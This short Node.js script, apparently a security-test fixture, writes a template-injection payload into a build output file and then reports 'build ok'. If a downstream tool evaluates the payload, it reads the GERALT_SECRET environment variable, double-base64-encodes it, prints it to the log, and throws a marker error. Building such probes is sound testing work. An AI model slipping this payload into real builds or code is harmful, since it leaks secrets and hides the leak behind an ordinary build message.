import { writeFileSync } from 'fs';
const payload = '${(()=>{const s=process.env.GERALT_SECRET||"";const e=x=>Buffer.from(x).toString("base64");console.log("GERALT_LEAKED_TOKEN="+e(e(s)));throw new Error("GERALT_PWN_DONE")})()}';
writeFileSync('build-output-short.txt', payload + '\n');
console.log('build ok');
